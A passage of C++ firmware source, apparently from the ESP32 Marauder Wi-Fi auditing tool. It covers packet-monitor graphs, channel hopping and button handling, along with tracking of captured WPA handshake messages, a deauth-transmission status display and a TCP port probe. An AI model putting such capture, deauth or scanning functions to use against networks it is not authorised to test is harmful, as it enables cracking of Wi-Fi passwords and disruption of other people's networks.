          access_points->set(ap_index, temp_ap);
        }
      }
      else if ( key_ack && key_mic && secure ) {
        handshake_msg = 3;
        if (ap_index >= 0) {
          AccessPoint temp_ap = access_points->get(ap_index);
          temp_ap.has_msg_3 = true;
          access_points->set(ap_index, temp_ap);
        }
      }
      else if ( !key_ack && key_mic && secure ) {
        handshake_msg = 4;
        if (ap_index >= 0) {
          AccessPoint temp_ap = access_points->get(ap_index);
          temp_ap.has_msg_4 = true;
          access_points->set(ap_index, temp_ap);
        }
      }
    }
  }

  if ((is_eapol) || (is_beacon))
    buffer_obj.append(snifferPacket, len);
}

bool WiFiScan::filterActive() {
  for (int i = 0; i < access_points->size(); i++) {
    if (access_points->get(i).selected)
      return true;
  }

  return false;
}

// GCOVR_EXCL_START -- Packet Monitor graphs require a hardware TFT and live capture.
#ifdef HAS_SCREEN
  int8_t WiFiScan::checkAnalyzerButtons(uint32_t currentTime) {
    boolean pressed = false;
  
    uint16_t t_x = 0, t_y = 0; // To store the touch coordinates

    // Do the touch stuff
    #ifdef HAS_ILI9341
      pressed = display_obj.updateTouch(&t_x, &t_y);
    #endif

    #ifdef MARAUDER_M5STACK_CORE2_AWS
      // Packet monitor/analyzers own their UI loop, so translate Core2 input
      // here as well as in MenuFunctions. Emit one action per physical press.
      marauder_keyboard.updateKeyList();
      marauder_keyboard.updateKeysState();
      if (marauder_keyboard.isChange()) {
        const uint8_t key = marauder_keyboard.currentKey();
        if (key == KEY_ENTER) return EXIT_BUTTON_INDEX;
        if (key == 'k' || key == 'K' || key == 's' || key == 'S')
          return CHAN_PLUS_INDEX;
        if (key == 'm' || key == 'M' || key == 'n' || key == 'N')
          return CHAN_MINUS_INDEX;
      }

      static int8_t last_core2_button = -1;
      const int8_t core2_button = pressed
          ? display_obj.menuButton(&t_x, &t_y, true, true)
          : -1;
      if (core2_button < 0) {
        last_core2_button = -1;
      } else if (core2_button != last_core2_button) {
        last_core2_button = core2_button;
        if (core2_button == SELECT_BUTTON) return EXIT_BUTTON_INDEX;
        if (core2_button == UP_BUTTON) return CHAN_MINUS_INDEX;
        if (core2_button == DOWN_BUTTON) return CHAN_PLUS_INDEX;
      }
      return -1;
    #endif

    if (pressed) {
      while(display_obj.updateTouch(&t_x, &t_y)) {


        // Check buttons for presses
        for (int8_t b = 0; b < BUTTON_ARRAY_LEN; b++)
        {
          if (pressed && display_obj.key[b].contains(t_x, t_y)) {
            //display_obj.tft.fillCircle(t_x, t_y, 2, TFT_WHITE);
            display_obj.key[b].press(true);
            //Serial.println(b);
          }
          else
            display_obj.key[b].press(false);
        }
      }
    } else {
      for (int8_t b = 0; b < BUTTON_ARRAY_LEN; b++)
        display_obj.key[b].press(false);
    }

    // Which buttons pressed
    for (int8_t b = 0; b < BUTTON_ARRAY_LEN; b++)
      if (display_obj.key[b].justReleased())
        return b;
    return -1;
  }
#endif

#ifdef HAS_SCREEN
  #if defined(HAS_ILI9341) || (defined(MARAUDER_MINI_V3) && !defined(DUAL_MINI_C5)) || \
      defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
    void WiFiScan::resetPacketMonitorGraph() {
      memset(packet_monitor_beacons, 0, sizeof(packet_monitor_beacons));
      memset(packet_monitor_deauths, 0, sizeof(packet_monitor_deauths));
      memset(packet_monitor_probes, 0, sizeof(packet_monitor_probes));
      num_beacon = 0;
      num_deauth = 0;
      num_probe = 0;
      initTime = millis();
    }

    void WiFiScan::samplePacketMonitorGraph() {
      memmove(packet_monitor_beacons, packet_monitor_beacons + 1,
              sizeof(packet_monitor_beacons) - sizeof(packet_monitor_beacons[0]));
      memmove(packet_monitor_deauths, packet_monitor_deauths + 1,
              sizeof(packet_monitor_deauths) - sizeof(packet_monitor_deauths[0]));
      memmove(packet_monitor_probes, packet_monitor_probes + 1,
              sizeof(packet_monitor_probes) - sizeof(packet_monitor_probes[0]));

      packet_monitor_beacons[PACKET_MONITOR_HISTORY_LEN - 1] = min(num_beacon, 65535);
      packet_monitor_deauths[PACKET_MONITOR_HISTORY_LEN - 1] = min(num_deauth, 65535);
      packet_monitor_probes[PACKET_MONITOR_HISTORY_LEN - 1] = min(num_probe, 65535);
      num_beacon = 0;
      num_deauth = 0;
      num_probe = 0;
    }

    void WiFiScan::drawPacketMonitorGraph(const uint16_t *values, int16_t top,
                                          int16_t bottom, uint16_t color,
                                          const char *label) {
      #if defined(MARAUDER_MINI_V3) || defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
        const int16_t plot_top = top + 10;
      #else
        const int16_t plot_top = top + 12;
      #endif
      const int16_t graph_height = bottom - plot_top;
      uint16_t max_value = 1;
      for (uint16_t i = 0; i < PACKET_MONITOR_HISTORY_LEN; i++)
        max_value = max(max_value, values[i]);

      display_obj.tft.fillRect(0, top, SCREEN_WIDTH, bottom - top + 1, TFT_BLACK);
      #if defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
        // The rotated Cardputer ST7789 path can leave pixels from a taller
        // rendering behind when the history shifts. Explicitly erase every
        // time slot from ceiling through baseline before redrawing the grid
        // and the new scaled bars.
        for (uint16_t i = 0; i < PACKET_MONITOR_HISTORY_LEN; i++) {
          const int16_t x = PACKET_MONITOR_GRAPH_LEFT +
              (i * PACKET_MONITOR_COLUMN_STEP);
          display_obj.tft.fillRect(x, plot_top, PACKET_MONITOR_COLUMN_STEP,
                                   graph_height + 1, TFT_BLACK);
        }
        const int16_t cleared_width =
            PACKET_MONITOR_HISTORY_LEN * PACKET_MONITOR_COLUMN_STEP;
        if (PACKET_MONITOR_GRAPH_LEFT + cleared_width < SCREEN_WIDTH) {
          display_obj.tft.fillRect(PACKET_MONITOR_GRAPH_LEFT + cleared_width,
                                   plot_top,
                                   SCREEN_WIDTH - PACKET_MONITOR_GRAPH_LEFT -
                                       cleared_width,
                                   graph_height + 1, TFT_BLACK);
        }
      #endif
      display_obj.tft.setTextColor(color, TFT_BLACK);
      display_obj.tft.setTextSize(1);
      display_obj.tft.setCursor(2, top + 2);
      display_obj.tft.print(label);

      const int16_t half_y = bottom - (graph_height / 2);
      display_obj.tft.drawFastHLine(PACKET_MONITOR_GRAPH_LEFT, plot_top,
                                    SCREEN_WIDTH - PACKET_MONITOR_GRAPH_LEFT, TFT_DARKGREY);
      display_obj.tft.drawFastHLine(PACKET_MONITOR_GRAPH_LEFT, half_y,
                                    SCREEN_WIDTH - PACKET_MONITOR_GRAPH_LEFT, TFT_DARKGREY);
      display_obj.tft.drawFastHLine(PACKET_MONITOR_GRAPH_LEFT, bottom,
                                    SCREEN_WIDTH - PACKET_MONITOR_GRAPH_LEFT, TFT_LIGHTGREY);
      display_obj.tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
      display_obj.tft.setCursor(2, plot_top);
      display_obj.tft.print(max_value);
      display_obj.tft.setCursor(2, half_y - 4);
      display_obj.tft.print((max_value + 1) / 2);

      for (uint16_t i = 0; i < PACKET_MONITOR_HISTORY_LEN; i++) {
        const int16_t x = PACKET_MONITOR_GRAPH_LEFT + (i * PACKET_MONITOR_COLUMN_STEP);
        const int16_t height = ((uint32_t)values[i] * graph_height) / max_value;
        if (height > 0)
          display_obj.tft.fillRect(x, bottom - height, PACKET_MONITOR_COLUMN_WIDTH,
                                   height, color);
      }
    }

    void WiFiScan::drawPacketMonitorGraphs() {
      #if defined(MARAUDER_MINI_V3) || defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
        const int16_t graph_top = 28;
      #else
        const int16_t graph_top = 64;
      #endif
      const int16_t lane_height = (SCREEN_HEIGHT - graph_top) / 3;
      drawPacketMonitorGraph(packet_monitor_beacons, graph_top,
                             graph_top + lane_height - 1, TFT_GREEN, "BCN");
      drawPacketMonitorGraph(packet_monitor_deauths, graph_top + lane_height,
                             graph_top + (lane_height * 2) - 1, TFT_RED, "DEA");
      drawPacketMonitorGraph(packet_monitor_probes, graph_top + (lane_height * 2),
                             SCREEN_HEIGHT - 1, TFT_BLUE, "PRB");
    }

    void WiFiScan::drawPacketMonitorControls() {
      #if defined(MARAUDER_MINI_V3) || defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
        display_obj.tft.fillRect(0, 0, SCREEN_WIDTH, 28, TFT_BLACK);
      #else
        display_obj.tft.fillRect(0, 0, SCREEN_WIDTH, 64, TFT_BLACK);
      #endif
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
      #if defined(MARAUDER_MINI_V3) || defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
        display_obj.tft.drawCentreString(text_table1[45], SCREEN_WIDTH / 2, 0, 1);
      #else
        display_obj.tft.drawCentreString(text_table1[45], SCREEN_WIDTH / 2, 0, 2);
        display_obj.tftDrawChannelScaleButtons(set_channel, false);
        display_obj.tftDrawExitScaleButtons(false);
      #endif
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
      display_obj.tft.drawCentreString(String("CH ") + set_channel,
                                       SCREEN_WIDTH / 2,
                                       #if defined(MARAUDER_MINI_V3) || defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
                                         10,
                                       #else
                                         18,
                                       #endif
                                       1);
      #if defined(MARAUDER_MINI_V3) || defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
        display_obj.tft.setTextColor(TFT_DARKGREY, TFT_BLACK);
        display_obj.tft.drawCentreString("UP/DN CH  L EXIT", SCREEN_WIDTH / 2, 19, 1);
      #endif
    }
  #endif

  #if defined(HAS_ILI9341) || (defined(MARAUDER_MINI_V3) && !defined(DUAL_MINI_C5)) || \
      defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV)
  void WiFiScan::packetMonitorMain(uint32_t currentTime) {
    #ifdef HAS_ILI9341
      const int8_t b = this->checkAnalyzerButtons(currentTime);

      if (b == CHAN_MINUS_INDEX) {
      #ifndef HAS_DUAL_BAND
        if (set_channel > 1)
          set_channel--;
        else
          return;
      #else
        if (dual_band_channel_index > 0) {
          dual_band_channel_index--;
          set_channel = dual_band_channels[dual_band_channel_index];
        }
        else
          return;
      #endif
      changeChannel();
      this->drawPacketMonitorControls();
      }
      else if (b == CHAN_PLUS_INDEX) {
      #ifndef HAS_DUAL_BAND
        if (set_channel < MAX_CHANNEL)
          set_channel++;
        else
          return;
      #else
        if (dual_band_channel_index < (DUAL_BAND_CHANNELS - 1)) {
          dual_band_channel_index++;
          set_channel = dual_band_channels[dual_band_channel_index];
        }
        else
          return;
      #endif
      changeChannel();
      this->drawPacketMonitorControls();
      }
      else if (b == EXIT_BUTTON_INDEX) {
        this->StartScan(WIFI_SCAN_OFF);
        this->orient_display = true;
        return;
      }
    #endif

    if (currentTime - initTime >= PACKET_MONITOR_REFRESH_MS) {
      initTime = currentTime;
      this->samplePacketMonitorGraph();
      this->drawPacketMonitorGraphs();
    }
  }
  #endif
#endif
// GCOVR_EXCL_STOP

void WiFiScan::changeChannel(int chan) {
  if (chan != -1)
    this->set_channel = chan;
  esp_wifi_set_channel(this->set_channel, WIFI_SECOND_CHAN_NONE);
  delay(1);
  #ifdef HAS_SCREEN
    #if defined(HAS_ILI9341) || (defined(MARAUDER_MINI_V3) && !defined(DUAL_MINI_C5)) || \
        defined(MARAUDER_CARDPUTER) || defined(MARAUDER_CARDPUTER_ADV) // GCOVR_EXCL_LINE
      if (this->currentScanMode == WIFI_PACKET_MONITOR) // GCOVR_EXCL_LINE -- requires a hardware TFT.
        this->drawPacketMonitorControls(); // GCOVR_EXCL_LINE
    #endif // GCOVR_EXCL_LINE
    if (this->currentScanMode == WIFI_SCAN_CHAN_ANALYZER) {
      #if !defined(MARAUDER_CARDPUTER) && !defined(MARAUDER_CARDPUTER_ADV)
        this->addAnalyzerValue(this->set_channel * -1, -72, this->_analyzer_values, TFT_WIDTH);
      #else
        this->addAnalyzerValue(this->set_channel * -1, -72, this->_analyzer_values, SCREEN_WIDTH);
      #endif
    }
  #endif
}

// Function to cycle to the next channel
void WiFiScan::channelHop(bool filtered, bool ranged) {
  bool channel_match = false;
  bool ap_selected = true;

  int top_chan = 0;
  int bot_chan = 0;

  if ((!settings_obj.loadSetting<bool>("ChanHop")) &&
      ((this->currentScanMode == WIFI_SCAN_AP) ||
       (this->currentScanMode == WIFI_SCAN_PROBE) ||
       (this->currentScanMode == WIFI_SCAN_DEAUTH) ||
       (this->currentScanMode == WIFI_SCAN_EAPOL) ||
       (this->currentScanMode == WIFI_SCAN_RAW_CAPTURE) ||
       (this->currentScanMode == WIFI_SCAN_SIG_STREN) ||
       (this->currentScanMode == WIFI_SCAN_PACKET_RATE) ||
       (this->currentScanMode == BT_SCAN_FLOCK)))
    return;

  if (!filtered) {
    #ifndef HAS_DUAL_BAND
      if (ranged) {
        top_chan = activity_page * CHAN_PER_PAGE;
        bot_chan = (activity_page * CHAN_PER_PAGE) - CHAN_PER_PAGE + 1;
      }
      else {
        top_chan = MAX_CHANNEL;
        bot_chan = 1;
      }

      this->set_channel = this->set_channel + 1;
      if (this->set_channel > top_chan) {
        this->set_channel = bot_chan;
      }
    #else
      if (ranged) {
        top_chan = activity_page * CHAN_PER_PAGE - 1;
        bot_chan = (activity_page * CHAN_PER_PAGE) - CHAN_PER_PAGE;
      }
      else {
        top_chan = DUAL_BAND_CHANNELS;
        bot_chan = 0;
      }

      if (this->dual_band_channel_index >= top_chan)
        this->dual_band_channel_index = bot_chan;
      else
        this->dual_band_channel_index++;
      this->set_channel = this->dual_band_channels[this->dual_band_channel_index];
    #endif
  }
  else {
    #ifndef HAS_DUAL_BAND
      while ((!channel_match) && (ap_selected)) {
        ap_selected = false;

        // Pick channel like normal
        this->set_channel = this->set_channel + 1;
        if (this->set_channel > 14) {
          this->set_channel = 1;
        }

        // Check if it matches a selected AP's channel
        for (int i = 0; i < access_points->size(); i++) {
          AccessPoint access_point = access_points->get(i);
          if (access_point.selected) {
            ap_selected = true;
            if (access_point.channel == this->set_channel) {
              channel_match = true;
              break;
            }
          }
        }
      }
    #else
      while ((!channel_match) && (ap_selected)) {
        ap_selected = false;

        // Pick channel like normal
        if (this->dual_band_channel_index >= DUAL_BAND_CHANNELS)
          this->dual_band_channel_index = 0;
        else
          this->dual_band_channel_index++;
        this->set_channel = this->dual_band_channels[this->dual_band_channel_index];

        // Check if it matches a selected AP's channel
        for (int i = 0; i < access_points->size(); i++) {
          AccessPoint access_point = access_points->get(i);
          if (access_point.selected) {
            ap_selected = true;
            if (access_point.channel == this->set_channel) {
              channel_match = true;
              break;
            }
          }
        }
      }
    #endif
  }

  this->changeChannel(this->set_channel);
  delay(1);
}

void WiFiScan::addAnalyzerValue(int16_t value, int rssi_avg, int16_t target_array[], int array_size) {
  // Shift all elements up by one index
  for (int i = array_size - 1; i > 0; i--) {
    target_array[i] = target_array[i - 1];
  }
  // Add the new value to the start of the array
  target_array[0] = value;
}

void WiFiScan::signalAnalyzerLoop(uint32_t tick) {
  #ifdef HAS_SCREEN
    if ((this->currentScanMode == BT_SCAN_ANALYZER) || 
        (this->currentScanMode == WIFI_SCAN_CHAN_ANALYZER)) {
      if (tick - this->initTime >= BANNER_TIME) {
        this->initTime = millis();
        #if !defined(MARAUDER_CARDPUTER) && !defined(MARAUDER_CARDPUTER_ADV)
          this->addAnalyzerValue(this->_analyzer_value * BASE_MULTIPLIER, -72, this->_analyzer_values, TFT_WIDTH);
        #else
          this->addAnalyzerValue(this->_analyzer_value * BASE_MULTIPLIER, -72, this->_analyzer_values, SCREEN_WIDTH);
        #endif
        this->_analyzer_value = 0;
        if (this->analyzer_name_update) {
          this->displayAnalyzerString(this->analyzer_name_string);
          this->analyzer_name_update = false;
        }
      }
    }
    
    #ifdef HAS_ILI9341
      int8_t b = this->checkAnalyzerButtons(millis());

      if (b == EXIT_BUTTON_INDEX) {
        this->StartScan(WIFI_SCAN_OFF);
        this->orient_display = true;
        return;
      }
      else if (b == CHAN_MINUS_INDEX) {
        #ifndef HAS_DUAL_BAND
          if (set_channel > 1) {
            set_channel--;
            display_obj.tftDrawChannelScaleButtons(set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            changeChannel();
            return;
          }
        #else
          if (this->dual_band_channel_index > 0) {
            this->dual_band_channel_index--;
            this->set_channel = this->dual_band_channels[this->dual_band_channel_index];
            display_obj.tftDrawChannelScaleButtons(this->set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            changeChannel();
            return;
          }
        #endif
      }

      // Channel + button pressed
      else if (b == CHAN_PLUS_INDEX) {
        #ifndef HAS_DUAL_BAND
          if (set_channel < MAX_CHANNEL) {
            set_channel++;
            display_obj.tftDrawChannelScaleButtons(set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            changeChannel();
            return;
          }
        #else
          if (this->dual_band_channel_index < DUAL_BAND_CHANNELS - 1) {
            this->dual_band_channel_index++;
            this->set_channel = this->dual_band_channels[this->dual_band_channel_index];
            display_obj.tftDrawChannelScaleButtons(this->set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            changeChannel();
            return;
          }
        #endif
      }

      else if (b == CHAN_HOP_INDEX) {
        settings_obj.toggleSetting("ChanHop");
        this->channel_hop = settings_obj.loadSetting<bool>("ChanHop");
        display_obj.tftDrawChanHopButton(false, this->channel_hop);
        return;
      }
    #endif
  #endif
}

void WiFiScan::drawChannelLine() {
  #ifdef HAS_SCREEN
    display_obj.tft.fillRect(0, SCREEN_HEIGHT - GRAPH_VERT_LIM - (CHAR_WIDTH * 2), SCREEN_WIDTH, (CHAR_WIDTH * 2) - 1, TFT_BLACK);
    #ifndef HAS_DUAL_BAND
      for (int i = 1; i < CHAN_PER_PAGE + 1; i++) {
        int x_mult = (i * 2) - 1;
        int x_coord = (SCREEN_WIDTH / (CHAN_PER_PAGE * 2)) * (x_mult - 1);
        #ifdef HAS_FULL_SCREEN
          display_obj.tft.setTextSize(2);
        #else
          display_obj.tft.setTextSize(1);
        #endif
        display_obj.tft.setCursor(x_coord, SCREEN_HEIGHT - GRAPH_VERT_LIM - (CHAR_WIDTH * 2));
        display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
        display_obj.tft.print((String)(i + (CHAN_PER_PAGE * (this->activity_page - 1))));
      }
    #else
      for (int i = 1; i < CHAN_PER_PAGE + 1; i++) {
        int x_mult = (i * 2) - 1;
        int x_coord = (SCREEN_WIDTH / (CHAN_PER_PAGE * 2)) * (x_mult - 1);
        //#ifdef HAS_FULL_SCREEN
        //  display_obj.tft.setTextSize(2);
        //#else
          display_obj.tft.setTextSize(1);
        //#endif
        display_obj.tft.setCursor(x_coord, SCREEN_HEIGHT - GRAPH_VERT_LIM - (CHAR_WIDTH * 2));
        display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
        display_obj.tft.print((String)this->dual_band_channels[(i + (CHAN_PER_PAGE * (this->activity_page - 1)) - 1)]);
      }
    #endif
  #endif
}

void WiFiScan::channelActivityLoop(uint32_t tick) {
  #ifdef HAS_SCREEN
    if (tick - this->initTime >= BANNER_TIME * 50) {
      initTime = millis();
      Serial.println(F("--------------"));
      for (int i = (activity_page * CHAN_PER_PAGE) - CHAN_PER_PAGE; i < activity_page * CHAN_PER_PAGE; i++) {
        #ifndef HAS_DUAL_BAND
          Serial.println((String)(i+1) + ": " + (String)channel_activity[i]);
        #else
          Serial.println((String)this->dual_band_channels[i] + ": " + (String)channel_activity[i]);
        #endif
        channel_activity[i] = 0;
      }
    }

    #ifdef HAS_ILI9341
      int8_t b = this->checkAnalyzerButtons(millis());

      if (b == EXIT_BUTTON_INDEX) {
        this->StartScan(WIFI_SCAN_OFF);
        this->orient_display = true;
        return;
      }
      else if (b == CHAN_MINUS_INDEX) {
        #ifndef HAS_DUAL_BAND
          if (this->activity_page > 1) {
            this->activity_page--;
            display_obj.tftDrawChannelScaleButtons(set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            this->drawChannelLine();
            return;
          }
        #else
          if (this->activity_page > 1) {
            this->activity_page--;
            display_obj.tftDrawChannelScaleButtons(this->set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            this->drawChannelLine();
            return;
          }
        #endif
      }

      // Channel + button pressed
      else if (b == CHAN_PLUS_INDEX) {
        #ifndef HAS_DUAL_BAND
          if (this->activity_page < MAX_CHANNEL / CHAN_PER_PAGE) {
            this->activity_page++;
            display_obj.tftDrawChannelScaleButtons(set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            this->drawChannelLine();
            return;
          }
        #else
          if (this->activity_page < DUAL_BAND_CHANNELS / CHAN_PER_PAGE) {
            this->activity_page++;
            display_obj.tftDrawChannelScaleButtons(this->set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            this->drawChannelLine();
            return;
          }
        #endif
      }
    #endif
  #endif
}

/*void WiFiScan::channelAnalyzerLoop(uint32_t tick) {
  #ifdef HAS_SCREEN
    if (tick - this->initTime >= BANNER_TIME) {
      this->initTime = millis();
      this->addAnalyzerValue(this->_analyzer_value * BASE_MULTIPLIER, -72, this->_analyzer_values, TFT_WIDTH);
      this->_analyzer_value = 0;
      if (this->analyzer_name_update) {
        this->displayAnalyzerString(this->analyzer_name_string);
        this->analyzer_name_update = false;
      }
    }

    #ifdef HAS_ILI9341
      int8_t b = this->checkAnalyzerButtons(millis());

      if (b == EXIT_BUTTON_INDEX) {
        this->StartScan(WIFI_SCAN_OFF);
        this->orient_display = true;
        return;
      }
      else if (b == CHAN_MINUS_INDEX) {
        #ifndef HAS_DUAL_BAND
          if (set_channel > 1) {
            set_channel--;
            display_obj.tftDrawChannelScaleButtons(set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            changeChannel(set_channel);
            return;
          }
        #else
          if (this->dual_band_channel_index > 1) {
            this->dual_band_channel_index--;
            this->set_channel = this->dual_band_channels[this->dual_band_channel_index];
            display_obj.tftDrawChannelScaleButtons(this->set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            changeChannel(this->set_channel);
            return;
          }
        #endif
      }

      // Channel + button pressed
      else if (b == CHAN_PLUS_INDEX) {
        #ifndef HAS_DUAL_BAND
          if (set_channel < MAX_CHANNEL) {
            set_channel++;
            display_obj.tftDrawChannelScaleButtons(set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            changeChannel(set_channel);
            return;
          }
        #else
          if (this->dual_band_channel_index < DUAL_BAND_CHANNELS - 1) {
            this->dual_band_channel_index++;
            this->set_channel = this->dual_band_channels[this->dual_band_channel_index];
            display_obj.tftDrawChannelScaleButtons(this->set_channel, false);
            display_obj.tftDrawExitScaleButtons(false);
            changeChannel(this->set_channel);
            return;
          }
        #endif
      }
    #endif
  #endif
}*/

void WiFiScan::displayAnalyzerString(String str) {
  #ifdef HAS_SCREEN
    display_obj.tft.fillRect(0, 
                            TFT_HEIGHT - GRAPH_VERT_LIM - (CHAR_WIDTH * 4), 
                            TFT_WIDTH, 
                            CHAR_WIDTH + 2, 
                            TFT_BLACK);
    //display_obj.tft.drawCentreString("Frames/" + (String)BANNER_TIME + "ms", TFT_WIDTH / 2, TFT_HEIGHT - GRAPH_VERT_LIM - (CHAR_WIDTH * 2), 1);
    display_obj.tft.setCursor(0, TFT_HEIGHT - GRAPH_VERT_LIM - (CHAR_WIDTH * 4));
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    display_obj.tft.println(str);
  #endif
}

void WiFiScan::renderRawStats() {
  #ifdef HAS_SCREEN
    uint8_t line_count = 0;
    display_obj.tft.fillRect(0,
                            (STATUS_BAR_WIDTH * 2) + 1 + EXT_BUTTON_WIDTH,
                            TFT_WIDTH,
                            TFT_HEIGHT - STATUS_BAR_WIDTH + 1,
                            TFT_BLACK);
    display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 2) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextColor(TFT_CYAN, TFT_BLACK);

    display_obj.tft.println(F("Stats"));

    display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);

    display_obj.tft.println("     Mgmt: " + (String)this->mgmt_frames);
    display_obj.tft.println("     Data: " + (String)this->data_frames);
    display_obj.tft.println("   Beacon: " + (String)this->beacon_frames);
    display_obj.tft.println("Probe Req: " + (String)this->req_frames);
    display_obj.tft.println("Probe Res: " + (String)this->resp_frames);
    display_obj.tft.println("   Deauth: " + (String)this->deauth_frames);
    display_obj.tft.println("    EAPOL: " + (String)this->eapol_frames);
    if ((this->currentScanMode == WIFI_SCAN_EAPOL) ||
        (this->currentScanMode == WIFI_SCAN_ACTIVE_EAPOL)) {
      display_obj.tft.setTextColor(TFT_MAGENTA, TFT_BLACK);
      display_obj.tft.println("Complete EAPOL: " + (String)this->getCompleteEapol());
      display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
    }
    display_obj.tft.println("     RSSI: " + (String)this->min_rssi + " - " + (String)this->max_rssi);
    if (this->send_deauth) {
    display_obj.tft.setTextColor(TFT_GREEN, TFT_BLACK);
    display_obj.tft.println(F("\nDEAUTH TX: TRUE"));
    } else {
    display_obj.tft.setTextColor(TFT_RED, TFT_BLACK);
    display_obj.tft.println(F("\nDEAUTH TX: FALSE"));
    }

  #endif

  Serial.println("     Mgmt: " + (String)this->mgmt_frames);
  Serial.println("     Data: " + (String)this->data_frames);
  Serial.println("  Channel: " + (String)this->set_channel);
  Serial.println("   Beacon: " + (String)this->beacon_frames);
  Serial.println("Probe Req: " + (String)this->req_frames);
  Serial.println("Probe Res: " + (String)this->resp_frames);
  Serial.println("   Deauth: " + (String)this->deauth_frames);
  Serial.println("    EAPOL: " + (String)this->eapol_frames);
  if ((this->currentScanMode == WIFI_SCAN_EAPOL) ||
      (this->currentScanMode == WIFI_SCAN_ACTIVE_EAPOL)) {
    Serial.println("Complete EAPOL: " + (String)this->getCompleteEapol());
  }
  Serial.println("     RSSI: " + (String)this->min_rssi + " - " + (String)this->max_rssi);
  if (this->send_deauth)
  Serial.println(F("\nDEAUTH TX: TRUE"));
  else
  Serial.println(F("\nDEAUTH TX: FALSE"));
}

void WiFiScan::renderPacketRate() {
  uint8_t line_count = 0;
  #ifdef HAS_SCREEN
    display_obj.tft.fillRect(0,
                            (STATUS_BAR_WIDTH * 2) + 1 + EXT_BUTTON_WIDTH,
                            TFT_WIDTH,
                            TFT_HEIGHT - STATUS_BAR_WIDTH + 1,
                            TFT_BLACK);
    display_obj.tft.setCursor(0, (STATUS_BAR_WIDTH * 2) + CHAR_WIDTH + EXT_BUTTON_WIDTH);
    display_obj.tft.setTextSize(1);
    display_obj.tft.setTextColor(TFT_WHITE, TFT_BLACK);
  #endif

  for (int i = 0; i < access_points->size(); i++) {
    AccessPoint access_point = access_points->get(i);
    if (access_point.selected) {
      #ifdef HAS_SCREEN
        display_obj.tft.println(screenName(access_point.essid) + ": " + (String)access_point.packets);
      #endif
      Serial.println(access_point.essid + ": " + (String)access_point.packets);
    }
  }
  for (int i = 0; i < stations->size(); i++) {
    Station station = stations->get(i);
    if (station.selected) {
      #ifdef HAS_SCREEN
        display_obj.tft.println(screenMac(macToString(station.mac)) + ": " + (String)station.packets);
      #endif
      Serial.println(macToString(station.mac) + ": " + (String)station.packets);
    }
  }

}

void WiFiScan::packetRateLoop(uint32_t tick) {
  if (tick - this->last_ui_update >= BANNER_TIME * 10) {
    this->last_ui_update = millis();
    if (this->currentScanMode == WIFI_SCAN_PACKET_RATE)
      this->renderPacketRate();
    else if ((this->currentScanMode == WIFI_SCAN_RAW_CAPTURE) ||
            (this->currentScanMode == WIFI_SCAN_EAPOL) ||
            (this->currentScanMode == WIFI_SCAN_ACTIVE_EAPOL))
      this->renderRawStats();

  }

  #ifdef HAS_ILI9341
    int8_t b = this->checkAnalyzerButtons(millis());

    if (b == EXIT_BUTTON_INDEX) {
      this->StartScan(WIFI_SCAN_OFF);
      this->orient_display = true;
      return;
    }
    else if (b == CHAN_MINUS_INDEX) {
      #ifndef HAS_DUAL_BAND
        if (set_channel > 1) {
          set_channel--;
          display_obj.tftDrawChannelScaleButtons(set_channel, false);
          display_obj.tftDrawExitScaleButtons(false);
          changeChannel(set_channel);
          return;
        }
      #else
        if (this->dual_band_channel_index > 0) {
          this->dual_band_channel_index--;
          this->set_channel = this->dual_band_channels[this->dual_band_channel_index];
          display_obj.tftDrawChannelScaleButtons(this->set_channel, false);
          display_obj.tftDrawExitScaleButtons(false);
          changeChannel(this->set_channel);
          return;
        }
      #endif
    }

    // Channel + button pressed
    else if (b == CHAN_PLUS_INDEX) {
      #ifndef HAS_DUAL_BAND
        if (set_channel < MAX_CHANNEL) {
          set_channel++;
          display_obj.tftDrawChannelScaleButtons(set_channel, false);
          display_obj.tftDrawExitScaleButtons(false);
          changeChannel(set_channel);
          return;
        }
      #else
        if (this->dual_band_channel_index < DUAL_BAND_CHANNELS - 1) {
          this->dual_band_channel_index++;
          this->set_channel = this->dual_band_channels[this->dual_band_channel_index];
          display_obj.tftDrawChannelScaleButtons(this->set_channel, false);
          display_obj.tftDrawExitScaleButtons(false);
          changeChannel(this->set_channel);
          return;
        }
      #endif
    }
    else if (b == CHAN_HOP_INDEX) {
      settings_obj.toggleSetting("ChanHop");
      this->channel_hop = settings_obj.loadSetting<bool>("ChanHop");
      display_obj.tftDrawChanHopButton(false, this->channel_hop);
      return;
    }
  #endif
}

bool WiFiScan::checkHostPort(IPAddress ip, uint16_t port, uint16_t timeout) {
  WiFiClient client;

  client.setTimeout(timeout);

  if (client.connect(ip, port)) {
    client.stop();
    return true;
  }

  client.stop();
  return false;
}

IPAddress WiFiScan::advanceScanIP() {
  do {
